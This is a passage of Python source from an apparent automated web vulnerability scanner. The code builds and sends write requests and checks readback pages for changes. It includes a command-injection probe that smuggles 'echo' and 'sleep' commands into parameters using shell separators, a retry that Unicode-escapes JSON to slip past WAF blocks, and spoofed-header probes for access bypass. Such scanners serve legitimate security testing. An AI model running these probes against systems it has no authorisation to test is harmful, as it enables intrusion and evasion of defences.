        "x-www-form-urlencoded" in ct
        or (not ct and (task.get("form_page") or _contract_value(task, "form_page", "")))
    )
    is_multipart = bool(
        "multipart/form-data" in ct
        or (not ct and (rc.get("has_file_input") is True or rc.get("file_fields")))
    )
    has_nested_val = any(
        isinstance(v, dict)
        or (isinstance(v, (list, tuple)) and any(isinstance(x, (dict, list, tuple)) for x in v))
        for v in payload.values()
    )
    form_payload = (
        {str(k): _flatten_form_field_value(v) for k, v in payload.items()}
        if has_nested_val else payload
    )
    json_variant = ("json", {"json": payload},
                    json.dumps(payload, ensure_ascii=False, default=str))
    form_variant = ("form", {"data": form_payload},
                    urllib.parse.urlencode(form_payload, doseq=True))
    if is_multipart:
        files = _multipart_files_for_contract(rc)
        file_names = set(files.keys())
        form_data = {
            str(k): _flatten_form_field_value(v)
            for k, v in payload.items()
            if str(k) not in file_names
        }
        audit = json.dumps(
            {"fields": form_data, "files": sorted(file_names)},
            ensure_ascii=False,
        )
        mp_kwargs = {"data": form_data or None}
        if files:
            mp_kwargs["files"] = files
        multipart_variant = ("multipart", mp_kwargs, audit)
        return [multipart_variant, json_variant, form_variant]
    if has_nested_val and ("json" in ct or isinstance(rc.get("graphql_op"), dict)):
        return [json_variant]
    if form_first:
        return [form_variant, json_variant]
    return [json_variant, form_variant]


def _first_write_send_kwargs(task, payload, *, prefer_json=False):
    """返回 (send_kwargs, audit_body, encoding_name)。"""
    variants = _write_request_variants(task, payload)
    if prefer_json:
        for enc, kw, audit_body in variants:
            if enc == "json":
                return kw, audit_body, enc
    enc, kw, audit_body = variants[0]
    return kw, audit_body, enc


def _structured_write_payload(rc, param, value):
    """若合同含 body_skeleton/graphql_op，生成仅替换目标叶节点的结构保真载荷。"""
    if not isinstance(rc, dict) or not contracts.structured_mutation_enabled():
        return None, ""
    return contracts.build_structured_write_payload(rc, param, value)


def _mutated_path_url(endpoint, rc, param, value):
    """仅当参数被合同声明为路径参数或路径占位符匹配时替换对应路径段。"""
    if not isinstance(rc, dict) or not endpoint:
        return None
    return contracts.mutate_url_path_param(endpoint, rc, param, value)


def _param_is_path_target(endpoint, rc, param, method):
    """判断参数是否应走路径段差分（而非查询/请求体）。"""
    if not isinstance(rc, dict) or not endpoint or not param:
        return False
    q_names = set(contracts.sanitize_param_names(rc.get("query_params") or ()))
    try:
        actual_q = {k for k, _ in urllib.parse.parse_qsl(urllib.parse.urlsplit(endpoint).query, keep_blank_values=True)}
    except ValueError:
        actual_q = set()
    if param in q_names or param in actual_q:
        return False
    b_names = set(contracts.sanitize_param_names(rc.get("body_params") or ()))
    if method in contracts.WRITE_METHODS and param in b_names:
        return False
    targets = contracts.path_param_targets(endpoint, rc)
    return any(name == param for name, _idx in targets)


def _write_payload_with_siblings(task, param, value, *, structured_fallback_flat=True, sibling_value="parallax_probe"):
    """构造写参数载荷：优先结构保真骨架，其次按合同补齐稳定兄弟字段。"""
    rc = task.get("request_contract") if isinstance(task, dict) and isinstance(task.get("request_contract"), dict) else {}
    structured, _ptr = _structured_write_payload(rc, param, value)
    if structured is not None:
        return structured
    if not structured_fallback_flat:
        return {param: value}
    form_defaults = rc.get("form_defaults") if isinstance(rc.get("form_defaults"), dict) else {}
    param_types = rc.get("param_types") if isinstance(rc.get("param_types"), dict) else {}
    file_fields = set(contracts.sanitize_param_names(rc.get("file_fields") or ()))
    body_params = contracts.sanitize_param_names(rc.get("body_params") or ())
    if not body_params and form_defaults:
        body_params = contracts.sanitize_param_names(list(form_defaults.keys()))
    payload = {}
    for other in body_params:
        if other == param or other in file_fields:
            continue
        payload[other] = contracts.typed_default_value(
            other, param_types=param_types, form_defaults=form_defaults,
            as_json=True, fallback=sibling_value,
        )
    if files_text := [f for f in file_fields if f != param][:4]:
        for fld in files_text:
            if fld not in payload:
                payload[fld] = sibling_value
    payload[param] = value
    return payload


_AUTH_REDIRECT_PATH_RE = re.compile(
    r"(?:^|/)(?:login|signin|sign-in|log-in|sso|oauth|auth/login|session/new)(?:/|$|\?)",
    re.I,
)
_GENERIC_TEXT_BODY_FIELDS = ("text", "content", "comment", "message", "body", "title")


def _write_accept_3xx_enabled() -> bool:
    return os.environ.get("FX_WRITE_ACCEPT_3XX", "1").strip() != "0"


def _is_write_accepted_response(resp, endpoint: str) -> bool:
    """判断写请求响应是否表示服务端已接受写入（兼容 Post/Redirect/Get 3xx 模式）。"""
    if resp is None:
        return False
    st = getattr(resp, "status_code", None)
    if not isinstance(st, int) or isinstance(st, bool):
        return False
    if 200 <= st < 300:
        return True
    if not _write_accept_3xx_enabled() or st not in (301, 302, 303, 307, 308):
        return False
    ep_str = str(endpoint or "").strip()
    ep_origin = contracts.url_origin(ep_str)
    if not ep_origin:
        return False
    headers = getattr(resp, "headers", None)
    if not hasattr(headers, "items"):
        return False
    loc = next((value for key, value in headers.items()
                if isinstance(key, str) and key.lower() == "location"), None)
    if not isinstance(loc, str) or not loc.strip():
        return False
    loc_clean = loc.strip()
    if "\\" in loc_clean or any(ord(c) < 32 or ord(c) == 127 for c in loc_clean):
        return False
    if contracts.has_ambiguous_url_syntax(loc_clean):
        return False
    try:
        resolved = urllib.parse.urljoin(ep_str, loc_clean)
    except ValueError:
        return False
    if contracts.has_ambiguous_url_syntax(resolved):
        return False
    if contracts.url_origin(resolved) != ep_origin:
        return False
    target_path = contracts.url_path(resolved)
    try:
        unquoted_target_path = urllib.parse.unquote(target_path)
    except Exception:                                            # noqa: BLE001
        unquoted_target_path = target_path
    if (_AUTH_REDIRECT_PATH_RE.search(unquoted_target_path)
            or _DESTRUCTIVE_ACTION_PATH_RE.search(unquoted_target_path)):
        return False
    return True


def _candidate_stored_write_fields(task: dict, b_cands: list[str], *, max_fields: int = 4) -> list[str]:
    """生成存储型写回读候选字段列表：
    - 若 request_contract.body_params 已由 L0 表单/API 契约明确观测到非空字段，严格尊重契约返回契约字段；
    - 仅当 request_contract.body_params 为空时，将 focus_params / need_params 与通用文本字段去重合并并硬截断至 max_fields。
    """
    limit = max(1, int(max_fields or 4))
    t = task if isinstance(task, dict) else {}
    rc = t.get("request_contract") if isinstance(t.get("request_contract"), dict) else {}
    contract_body = contracts.sanitize_param_names(rc.get("body_params") or ())
    if contract_body:
        focus = contracts.sanitize_param_names(t.get("focus_params") or ())
        ordered = [f for f in focus if f in contract_body] + [f for f in contract_body if f not in focus]
        return ordered[:limit]
    # 两个调用方传入的 b_cands 都已包含清洗后的 focus_params / need_params。
    merged = contracts.sanitize_param_names(b_cands + list(_GENERIC_TEXT_BODY_FIELDS))
    return (merged or list(_GENERIC_TEXT_BODY_FIELDS))[:limit]


def feedback_bypass_enabled() -> bool:
    return os.environ.get("FX_FEEDBACK_BYPASS", "1").strip() != "0"


def _unicode_escape_json_str(val: str) -> str:
    parts = ['"']
    for ch in str(val):
        cp = ord(ch)
        if cp <= 0xFFFF:
            parts.append(f"\\u{cp:04x}")
        else:
            parts.append(json.dumps(ch, ensure_ascii=True)[1:-1])
    parts.append('"')
    return "".join(parts)


def encode_json_unicode_values(obj) -> str:
    """将 JSON 载荷中的字符串值序列化为标准 RFC 8259 \\u00xx Unicode 转义，服务端 json.loads 解析结果 100% 等价。"""
    import math as _math
    if isinstance(obj, dict):
        items = [
            f"{json.dumps(str(k), ensure_ascii=False)}: {encode_json_unicode_values(v)}"
            for k, v in obj.items()
        ]
        return "{" + ", ".join(items) + "}"
    if isinstance(obj, (list, tuple)):
        return "[" + ", ".join(encode_json_unicode_values(x) for x in obj) + "]"
    if isinstance(obj, str):
        return _unicode_escape_json_str(obj)
    if obj is None or isinstance(obj, bool):
        return json.dumps(obj)
    if isinstance(obj, int):
        return json.dumps(obj)
    if isinstance(obj, float):
        return json.dumps(obj) if _math.isfinite(obj) else "null"
    return _unicode_escape_json_str(str(obj))


def _is_waf_block_403(resp) -> bool:
    if resp is None or getattr(resp, "status_code", None) != 403:
        return False
    sig = _rate_breaker.classify_defense_signal(
        403,
        headers=getattr(resp, "headers", None),
        body=(getattr(resp, "text", "") or "")[:8192],
    )
    return bool(sig.get("blocked") and sig.get("kind") == "waf_block")


def _should_negotiate_alt_carrier(resp) -> bool:
    st = getattr(resp, "status_code", None)
    if st in (400, 415, 422):
        return True
    if not feedback_bypass_enabled():
        return False
    if st == 406:
        return True
    if st == 403:
        sig = _rate_breaker.classify_defense_signal(
            st,
            headers=getattr(resp, "headers", None),
            body=(getattr(resp, "text", "") or "")[:8192],
        )
        return bool(sig.get("blocked"))
    return False


def _send_write_with_contract(req_fn, task, method, endpoint, payload, *, headers=None):
    """发送一条写请求；在首编码被 400/406/415/422 或防护网关拒绝时按标准媒体类型协商回退另一编码，
    并在观测到 WAF 规则拦截时对 JSON 载体支持 1 次 RFC 8259 \\u00xx Unicode 转义重试。

    返回 (response|None, encoding, audit_body)。成功（2xx 或同源非登录 PRG 3xx）或最终失败都会返回最后一次尝试。
    """
    last = (None, "", "")
    extra_headers = dict(headers or {})
    unicode_retried = False
    for idx, (enc, kwargs, audit_body) in enumerate(_write_request_variants(task, payload)):
        if idx > 0 and last[0] is not None and not _should_negotiate_alt_carrier(last[0]):
            break
        send_kw = dict(kwargs)
        if extra_headers:
            send_kw["headers"] = dict(extra_headers)
        try:
            resp = req_fn(method, endpoint, timeout=10, allow_redirects=False, **send_kw)
        except Exception:                                         # noqa: BLE001
            # 写请求绝不因异常重试（避免 TypeError/超时路径二次落写）。
            return last if last[0] is not None else (None, "", "")
        if resp is None:
            return last
        last = (resp, enc, audit_body)
        if _is_write_accepted_response(resp, endpoint):
            return last
        if (
            enc == "json"
            and not unicode_retried
            and feedback_bypass_enabled()
            and _rate_breaker.unified_rate_guard_enabled()
            and _is_waf_block_403(resp)
        ):
            surv_guard = _rate_breaker.current_run_guard()
            if surv_guard is not None and not surv_guard.waf_observed(endpoint):
                surv_guard.record_response(
                    endpoint,
                    403,
                    getattr(resp, "headers", None),
                    (getattr(resp, "text", "") or "")[:8192],
                )
            waf_ready = surv_guard.waf_observed(endpoint) if surv_guard is not None else True
            if waf_ready:
                unicode_retried = True
                safe_payload = payload if isinstance(payload, (dict, list, tuple)) else {}
                u_body = encode_json_unicode_values(safe_payload)
                u_hdrs = dict(extra_headers)
                if not any(str(hk).lower() == "content-type" for hk in u_hdrs):
                    u_hdrs["Content-Type"] = "application/json"
                try:
                    u_resp = req_fn(
                        method,
                        endpoint,
                        timeout=10,
                        allow_redirects=False,
                        data=u_body.encode("utf-8"),
                        headers=u_hdrs,
                    )
                except Exception:                                 # noqa: BLE001
                    return last
                if u_resp is not None:
                    last = (u_resp, "json_unicode", u_body)
                    if _is_write_accepted_response(u_resp, endpoint):
                        return last
    return last


def _action_readback_excluded(task, endpoint):
    """动作端点自身仅在未被显式声明为 readback 时可从回读候选排除（防 GET 副作用）。"""
    base = str(endpoint or "").split("?", 1)[0].rstrip("/")
    if not base:
        return False
    try:
        explicit, _from_rb = contracts.resolve_explicit_readback_urls(
            task if isinstance(task, dict) else {}, endpoint)
    except Exception:                                             # noqa: BLE001
        explicit = []
    for u in explicit or ():
        if isinstance(u, str) and u.split("?", 1)[0].rstrip("/") == base:
            return False
    return True


_DESTRUCTIVE_ACTION_PATH_RE = re.compile(
    r"(?:^|/)(?:delete|remove|revoke|logout|signout|destroy|drop|purge|"
    r"deactivate|disable|reset|restore)(?:/|$)", re.I)


def _prune_action_readback(cands, task, endpoint, *, always=False, keep_urls=None):
    """从回读候选中剔除动作端点自身；有安全替代页时优先，避免 GET 写端点副作用。

    always=True 用于上传：上传写响应/同路径回显不得冒充独立回读。
    显式 readback_url 或非破坏性写响应显式指针（Location / JSON url）指向动作端点时放行。
    """
    items = [u for u in (cands or ()) if isinstance(u, str) and u
             and not _DESTRUCTIVE_ACTION_PATH_RE.search(urllib.parse.unquote(contracts.url_path(u)))]
    base = str(endpoint or "").split("?", 1)[0].rstrip("/")
    safe = [u for u in items if u.split("?", 1)[0].rstrip("/") != base]
    if always:
        return safe
    if not safe or not _action_readback_excluded(task, endpoint):
        return items
    # 响应指针仅放行它指向的完整 URL，不能顺带放行同路径的其他 query。
    return [u for u in items if u in safe or u in (keep_urls or ())]


def _read_readback_pages(req_fn, audit_fn, rundir, urls, source, *, limit=5):
    """按顺序读取同源回读候选页，返回 {url: page}（只读，不跟随重定向）。"""
    out = {}
    if not isinstance(urls, (list, tuple)):
        return out
    for url in urls[:limit]:
        if not isinstance(url, str) or not url or url in out:
            continue
        body, st, ref, ct = _read_snapshot_text(req_fn, audit_fn, rundir, url, source)
        out[url] = {"url": url, "body": body or "", "status": st,
                    "ref": ref or "", "content_type": ct or ""}
    return out


def _pick_write_readback(task, endpoint, runtime, pre_pages, write_resp, marker, *,
                         req_fn, audit_fn, rundir, source, exclude_urls=None,
                         prune_action=False):
    """多候选写后回读：响应指针优先、L0 展示页次之，选差分最强的一页。

    返回 {"url","before","after","diff"} 或 None；跨源候选由 discover_readback_candidates 拦截。
    """
    if not isinstance(pre_pages, dict):
        pre_pages = {}
    cands = discover_readback_candidates(task, endpoint, write_resp=write_resp, runtime=runtime)
    if prune_action:
        resp_ptrs = (
            extract_response_readback_urls(
                tools.normalize_url(endpoint or ""),
                status=getattr(write_resp, "status_code", None),
                headers=dict(getattr(write_resp, "headers", None) or {}),
                body=getattr(write_resp, "text", None) or "",
            )
            if write_resp is not None
            else []
        )
        cands = _prune_action_readback(cands, task, endpoint, keep_urls=resp_ptrs)
    _exclude = {
        str(u).split("?", 1)[0].rstrip("/")
        for u in (exclude_urls or ())
        if isinstance(u, str) and u
    }
    best = None
    best_rank = -1
    for idx, url in enumerate(cands[:6]):
        if str(url).split("?", 1)[0].rstrip("/") in _exclude:
            continue
        if prune_action and getattr(write_resp, "status_code", None) in (301, 302, 303, 307, 308):
            baseline_status = pre_pages.get(url, {}).get("status")
            if not isinstance(baseline_status, int) or not 200 <= baseline_status < 300:
                continue
        has_pre = url in pre_pages
        if not marker and not has_pre:
            # 无受控标记的状态差分必须存在同一 URL 的写前基线，禁止将空基线与静态页误判为状态变更。
            continue
        pre = pre_pages.get(url) or {"url": url, "body": "", "status": None,
                                     "ref": "", "content_type": ""}
        if not marker and pre.get("status") is None:
            continue
        body, st, ref, ct = _read_snapshot_text(req_fn, audit_fn, rundir, url, source)
        if not (isinstance(st, int) and 200 <= st < 300):
            continue
        diff = evidence_assert.assess_write_readback_diff(
            pre.get("body") or "", body or "", marker,
            before_status=pre.get("status"), after_status=st, content_type=ct,
        )
        if not diff.get("changed"):
            continue
        ct_low = str(ct or "").lower()
        # 候选顺序本身即优先级（响应指针 > 显式声明 > L0 展示页 > 推断路径）。
        rank = 20 + max(0, 6 - idx)
        if diff.get("marker_added"):
            rank += 40
        if "json" not in ct_low:
            rank += 3
        if st == 200:
            rank += 1
        if rank > best_rank:
            best_rank = rank
            best = {"url": url, "before": pre.get("body") or "",
                    "before_status": pre.get("status"), "after": body or "",
                    "after_status": st, "after_ref": ref or "",
                    "content_type": ct or "", "diff": diff}
        if diff.get("marker_added") and "json" not in ct_low:
            break
    return best


_HASH_ROUTE_KEYS = (
    "q", "query", "search", "keyword", "term", "text", "msg", "message",
    "tab", "view", "page", "section", "mode", "name", "id", "url",
    "redirect", "next", "target", "lang",
)


_INLINE_SCRIPT_BLOCK_RE = re.compile(r"<script\b[^>]*>([\s\S]{1,32768}?)</script>", re.I)
_HASH_API_SIGNAL_RE = re.compile(r"\b(?:location\.(?:hash|search)|URLSearchParams|hashchange)\b|\.\s*hash\b")
_HASH_KEY_PATTERNS = (
    re.compile(r"""\.get\(\s*['"]([A-Za-z_][A-Za-z0-9_\-]{0,31})['"]\s*\)"""),
    re.compile(r"""(?:[\?&^]|\\b|\(\?:[\^&|]+\))([A-Za-z_][A-Za-z0-9_\-]{0,31})\s*="""),
    re.compile(r"""['"]#?(?:[\?&])?([A-Za-z_][A-Za-z0-9_\-]{0,31})=['"]"""),
)


def _extract_inline_hash_keys(html_text):
    """从同源 HTML 内联脚本中静态识别读取 location.hash / URLSearchParams 的键名。"""
    if not isinstance(html_text, str) or "<script" not in html_text.lower():
        return []
    found = []
    for m in _INLINE_SCRIPT_BLOCK_RE.finditer(html_text):
        blk = m.group(1) or ""
        if not _HASH_API_SIGNAL_RE.search(blk):
            continue
        for rx in _HASH_KEY_PATTERNS:
            for km in rx.finditer(blk):
                key = str(km.group(1) or "").strip()
                if key and key not in found and re.fullmatch(r"[A-Za-z_][A-Za-z0-9_\-]{0,31}", key):
                    found.append(key)
    return found[:8]


def _fragment_url_variants(url, payload, task=None, *, limit=18, extra_keys=None):
    """构造裸 fragment 与 key=value 形式（#q=... / #tab=...）的同源观察 URL。"""
    if not isinstance(url, str) or not url:
        return []
    try:
        parts = urllib.parse.urlsplit(url)
    except ValueError:
        return []
    base = urllib.parse.urlunsplit((parts.scheme, parts.netloc, parts.path, parts.query, ""))
    payload_s = str(payload or "")
    if not payload_s:
        return [base]
    keys = []
    t = task if isinstance(task, dict) else {}
    rc = t.get("request_contract") if isinstance(t.get("request_contract"), dict) else {}
    raw_keys = []
    for src in (extra_keys, t.get("focus_params"), rc.get("query_params"), rc.get("body_params")):
        raw_keys.extend(contracts.sanitize_param_names(src or ()))
    for raw in raw_keys:
        k = str(raw or "").strip()
        if k and k not in keys and re.fullmatch(r"[A-Za-z_][A-Za-z0-9_\-]{0,31}", k):
            keys.append(k)
    for k in _HASH_ROUTE_KEYS:
        if k not in keys:
            keys.append(k)
    out = [base + "#" + urllib.parse.quote(payload_s, safe="")]
    for k in keys[:max(1, limit - 1)]:
        out.append(base + "#" + k + "=" + urllib.parse.quote(payload_s, safe=""))
    return list(dict.fromkeys(out))


def _browser_url_variants(url, payload, task=None, *, limit=18, extra_keys=None):
    """浏览器观察候选 URL：优先测试显式查询参数（location.search DOM 路径），再测试 #key=value 与裸 fragment。"""
    variants = _fragment_url_variants(url, payload, task, limit=limit, extra_keys=extra_keys)
    if not variants:
        return []
    frag_ordered = variants[1:] + variants[:1]
    payload_s = str(payload or "")
    if not payload_s or os.environ.get("FX_MODERN_WEB_PRIMITIVES", "1").strip() == "0":
        return frag_ordered
    t = task if isinstance(task, dict) else {}
    rc = t.get("request_contract") if isinstance(t.get("request_contract"), dict) else {}
    q_keys = []
    for src in (t.get("focus_params"), rc.get("query_params")):
        for k in contracts.sanitize_param_names(src or ()):
            if k not in q_keys:
                q_keys.append(k)
    if not q_keys:
        return frag_ordered
    try:
        sp = urllib.parse.urlsplit(url)
        base_q = dict(urllib.parse.parse_qsl(sp.query, keep_blank_values=True))
    except ValueError:
        return frag_ordered
    query_variants = []
    for qk in q_keys[:2]:
        qm = dict(base_q)
        qm[qk] = payload_s
        qu = urllib.parse.urlunsplit((sp.scheme, sp.netloc, sp.path, urllib.parse.urlencode(qm, doseq=True), ""))
        query_variants.append(qu)
    return list(dict.fromkeys(query_variants + frag_ordered))[:max(4, limit + len(query_variants))]


_CMDI_PARAM_HINTS = (
    "cmd", "command", "exec", "execute", "ping", "host", "hostname", "ip",
    "target", "domain", "url", "addr", "address", "query", "q", "name",
)


def _cmdi_param_candidates(task, q_cands, b_cands, method):
    """按参数名语义与请求契约挑选命令注入候选字段（零靶场词）。"""
    t = task if isinstance(task, dict) else {}
    pool = list(contracts.sanitize_param_names(t.get("focus_params") or ()))
    if method == "GET":
        pool += list(contracts.sanitize_param_names(q_cands or ()))
    else:
        pool += list(contracts.sanitize_param_names(b_cands or ()))
    pool += list(contracts.sanitize_param_names(t.get("need_params") or ()))
    scored = []
    for idx, raw in enumerate(dict.fromkeys(str(x) for x in pool if str(x).strip())):
        low = str(raw).lower()
        hit = next((i for i, h in enumerate(_CMDI_PARAM_HINTS)
                    if h == low or h in low), None)
        scored.append((0 if hit is not None else 1, hit if hit is not None else 99, idx, str(raw)))
    scored.sort()
    return [x[3] for x in scored]


def _send_param_observation(req_fn, audit_fn, rundir, task, method, endpoint,
                            param, value, *, source, phase):
    """发送一个参数值并记录耗时/审计（GET 改 query 或路径段，写方法按结构骨架/契约编码）。"""
    parts = urllib.parse.urlsplit(endpoint)
    rc = task.get("request_contract") if isinstance(task, dict) and isinstance(
        task.get("request_contract"), dict) else {}
    if method in ("GET", "HEAD", "DELETE"):
        path_url = (
            _mutated_path_url(endpoint, rc, param, value)
            if _param_is_path_target(endpoint, rc, param, method) else None
        )
        if path_url:
            url = path_url
        else:
            q = dict(urllib.parse.parse_qsl(parts.query, keep_blank_values=True))
            q[param] = value
            url = urllib.parse.urlunsplit(
                (parts.scheme, parts.netloc, parts.path,
                 urllib.parse.urlencode(q, doseq=True), parts.fragment))
        send_kw = {}
        audit_body = url
        body = None
    else:
        path_url = (
            _mutated_path_url(endpoint, rc, param, value)
            if _param_is_path_target(endpoint, rc, param, method) else None
        )
        url = path_url or endpoint
        structured, _ptr = _structured_write_payload(rc, param, value)
        ct = str(rc.get("content_type") or "").lower()
        is_multipart = ("multipart" in ct) or (not ct and (rc.get("has_file_input") is True or rc.get("file_fields")))
        if structured is not None:
            body = structured
            send_kw, audit_body, _enc = _first_write_send_kwargs(
                task, body, prefer_json=True,
            )
        elif is_multipart:
            body = _write_payload_with_siblings(task, param, value)
            send_kw, audit_body, _enc = _first_write_send_kwargs(
                task, body, prefer_json=False,
            )
        else:
            body = {param: value}
            obs_enc = str((task.get("_obs_encoding") if isinstance(task, dict) else "") or "").lower()
            prefer_form = ("x-www-form-urlencoded" in ct) or (not ct and obs_enc == "form")
            if prefer_form:
                send_kw = {"data": body}
                audit_body = urllib.parse.urlencode(body, doseq=True)
            else:
                send_kw = {"json": body}
                audit_body = json.dumps(body, ensure_ascii=False)
    t0 = time.monotonic()
    try:
        resp = req_fn(method, url, timeout=10, allow_redirects=False, **send_kw)
        if (
            method not in ("GET", "HEAD", "DELETE")
            and body is not None
            and not str(rc.get("content_type") or "").strip()
            and getattr(resp, "status_code", None) in (400, 415, 422)
        ):
            alt_kw = {"json": body} if "data" in send_kw else {"data": body}
            alt_audit = (
                json.dumps(body, ensure_ascii=False)
                if "json" in alt_kw
                else urllib.parse.urlencode(body, doseq=True)
            )
            t0 = time.monotonic()
            alt_resp = req_fn(method, url, timeout=10, allow_redirects=False, **alt_kw)
            if alt_resp is not None and (
                200 <= int(getattr(alt_resp, "status_code", 0) or 0) < 300
                or getattr(alt_resp, "status_code", None) not in (400, 415, 422)
            ):
                resp = alt_resp
                audit_body = alt_audit
    except Exception as exc:                                      # noqa: BLE001
        return {"status": None, "body": "", "elapsed_ms": None, "url": url,
                "param": param, "value": value, "ref": "", "line": None,
                "log_path": "", "error": type(exc).__name__}
    elapsed_ms = (time.monotonic() - t0) * 1000.0
    try:
        ref, ln, lp = audit_fn(
            rundir, method=method, url=url, request_body=audit_body,
            status=resp.status_code, body=resp.text or "",
            identity=getattr(resp, "identity_used", None), source=source,
            extra={"phase": phase, "param": param})
    except Exception:                                             # noqa: BLE001
        ref, ln, lp = "", None, ""
    return {"status": resp.status_code, "body": resp.text or "",
            "elapsed_ms": elapsed_ms, "url": url, "param": param,
            "value": value, "ref": ref, "line": ln, "log_path": lp,
            "content_type": _lower_headers(getattr(resp, "headers", None)).get("content-type", "")}


def _run_cmdi_differential(task, runtime, q_cands, b_cands, *, attempts_out=None):
    """命令注入主动差分：受控算术回显优先，单次 sleep 时延差分兜底（均无破坏性）。"""
    endpoint = str(task.get("endpoint") or "")
    method = str(task.get("method") or "GET").upper()
    rundir = runtime.get("rundir")
    req_fn = runtime["request_fn"]
    audit_fn = runtime["audit_fn"]
    mk_att = runtime["harness_attempt_fn"]
    attach_att = runtime["attach_audit_fn"]
    params = _cmdi_param_candidates(task, q_cands, b_cands, method)
    if not params:
        return None
    param = params[0]
    prefix = "127.0.0.1"
    a, b = 11 + (uuid.uuid4().int % 89), 101 + (uuid.uuid4().int % 899)
    marker = "parallax%d" % (a * b)
    if marker in str(prefix):
        marker = "w" + marker
    attempts = []

    def _record(entry, phase):
        if not entry.get("status"):
            return
        att = mk_att(task, method, entry["url"], None, entry["status"],
                     entry["body"], False, f"命令注入主动差分未成立（{phase}）",
                     source="cmdi_differential")
        attach_att(att, ev_ref=entry.get("ref") or "",
                   ev_refs=[entry["ref"]] if entry.get("ref") else None,
                   log_path=entry.get("log_path") or "",
                   audit_line=entry.get("line"))
        attempts.append(_project_assert_fields(att))

    baseline = _send_param_observation(
        req_fn, audit_fn, rundir, task, method, endpoint, param, prefix,
        source="cmdi_differential", phase="baseline")
    if not (isinstance(baseline.get("status"), int) and 200 <= baseline["status"] < 300):
        _record(baseline, "baseline")
        if attempts_out is not None:
            attempts_out.extend(attempts)
        return None

    operators = (";", "&&", "|", "\n")
    found = None
    matched_sep = ""
    probe_specs = [
        (sep, "%s%s echo parallax$((%d*%d))" % (prefix, sep, a, b))
        for sep in operators
    ]
    for sep, payload in probe_specs:
        injected = _send_param_observation(
            req_fn, audit_fn, rundir, task, method, endpoint, param, payload,
            source="cmdi_differential", phase="injected")
        if not (isinstance(injected.get("status"), int) and 200 <= injected["status"] < 300):
            continue
        if marker not in str(injected.get("body") or ""):
            continue
        if marker in str(baseline.get("body") or ""):
            continue
        raw_literal = "%s %s" % (injected.get("url") or "", str(payload))
        ctx = _build_ctx(
            task, actor_id=(runtime.get("task_auth") or {}).get("identity_id") or "anonymous",
            req_method=method, req_url=endpoint,
            differential={
                "marker": marker,
                "raw_input": raw_literal,
                "baseline": {"status": baseline.get("status"), "body": baseline.get("body")},
                "injected": {"status": injected.get("status"), "body": injected.get("body")},
                "control": {"status": baseline.get("status"), "body": baseline.get("body")},
            },
            runtime=runtime,
        )
        verdict = evidence_assert.assess_evidence(
            "cmdi", injected.get("body") or "", json.dumps({"url": injected["url"]}),
            injected["status"], json.dumps({"content_type": injected.get("content_type") or ""}),
            context=ctx,
        )
        verdict = _pin_task_resource(verdict, endpoint)
        if verdict.get("passed"):
            found = (injected, verdict, marker)
            matched_sep = sep
            break

    if found is None and os.environ.get("FX_CMDI_TIME_DIFF", "1") != "0":
        delay_ms = 2000
        t_probe = _send_param_observation(
            req_fn, audit_fn, rundir, task, method, endpoint, param,
            "%s; sleep %d" % (prefix, delay_ms // 1000),
            source="cmdi_differential", phase="time_injected")
        t_ctrl = _send_param_observation(
            req_fn, audit_fn, rundir, task, method, endpoint, param, prefix,
            source="cmdi_differential", phase="time_control")
        if (isinstance(t_probe.get("status"), int) and 200 <= t_probe["status"] < 300
                and isinstance(t_ctrl.get("status"), int) and 200 <= t_ctrl["status"] < 300
                and isinstance(t_probe.get("elapsed_ms"), (int, float))):
            ctx = _build_ctx(
                task, actor_id=(runtime.get("task_auth") or {}).get("identity_id") or "anonymous",
                req_method=method, req_url=endpoint,
                differential={
                    "delay_ms": delay_ms,
                    "baseline": {"status": baseline.get("status"),
                                 "body": baseline.get("body"),
                                 "elapsed_ms": baseline.get("elapsed_ms")},
                    "injected": {"status": t_probe.get("status"),
                                 "body": t_probe.get("body"),
                                 "elapsed_ms": t_probe.get("elapsed_ms")},
                    "control": {"status": t_ctrl.get("status"),
                                "body": t_ctrl.get("body"),
                                "elapsed_ms": t_ctrl.get("elapsed_ms")},
                },
                runtime=runtime,
            )
            verdict = evidence_assert.assess_evidence(
                "cmdi", t_probe.get("body") or "", json.dumps({"url": t_probe["url"]}),
                t_probe["status"], "", context=ctx,
            )
            verdict = _pin_task_resource(verdict, endpoint)
            if verdict.get("passed"):
                found = (t_probe, verdict, "sleep-%dms" % delay_ms, t_ctrl)
                matched_sep = ";"

    if found is None:
        for entry in (baseline,):
            _record(entry, "baseline")
        if attempts_out is not None:
            attempts_out.extend(attempts)
        return None

    if len(found) == 4:
        injected, verdict, proof, ctrl_entry = found
    else:
        injected, verdict, proof = found
        ctrl_entry = None
    reason = str(verdict.get("reason") or "")
    baseline_ref = baseline.get("ref") or ""
    if not baseline_ref:
        baseline_ref, _bln, _blp = audit_fn(
            rundir, method=method, url=baseline.get("url") or endpoint, status=baseline.get("status"),
            body=baseline.get("body") or "", source="cmdi_differential",
            extra={"phase": "baseline_final"})
    ctrl_ref = (ctrl_entry or {}).get("ref") or ""
    refs = list(dict.fromkeys(r for r in (baseline_ref, injected.get("ref"), ctrl_ref) if r))
    atts = []
    for ent, ok, why in ((baseline, False, "命令注入基线对照（未注入受控命令）"),
                         (injected, True, reason)):
        a = mk_att(task, method, ent.get("url") or endpoint, None, ent.get("status"),
                   ent.get("body") or "", ok, why, source="cmdi_differential")
        if ok:
            a.update(_verdict_attempt_fields(verdict))
        attach_att(a, ev_ref=ent.get("ref") or (baseline_ref if ent is baseline else ""),
                   ev_refs=refs, log_path=ent.get("log_path") or "",
                   audit_line=ent.get("line"))
        atts.append(a)
    return _commit_confirmed_finding(
        task, atts, attempts_out, attack="cmdi", endpoint=endpoint, method=method,
        title=f"命令注入：{endpoint} 的 {param} 参数可执行受控命令（{reason[:80]}）",
        model_evidence=json.dumps({"baseline": (baseline.get("body") or "")[:240], "injected": (injected.get("body") or "")[:240], "proof": proof}, ensure_ascii=False),
        request={"method": method, "url": injected.get("url") or endpoint, "body": None},
        response_short=(injected.get("body") or ""),
        evidence_ref=injected.get("ref") or baseline_ref, evidence_refs=refs,
        source="harness:param_differential:cmdi", reason=reason, verdict=verdict,
        extra_fields={"cmdi_differential": {"param": param, "proof": proof, "sep": matched_sep, "baseline_url": baseline.get("url"), "injected_url": injected.get("url")}},
    )




_SINGLE_BYPASS_HEADER_PROBES = (
    ("X-Forwarded-For", "127.0.0.1"),
    ("X-Real-IP", "127.0.0.1"),
    ("X-Forwarded-Host", "localhost"),
    ("X-Original-URL", "{path}"),
    ("X-Rewrite-URL", "{path}"),
    ("X-HTTP-Method-Override", "GET"),
)


def _single_bypass_header_variants(endpoint):
    path = contracts.url_path(endpoint) or "/"
    out = []
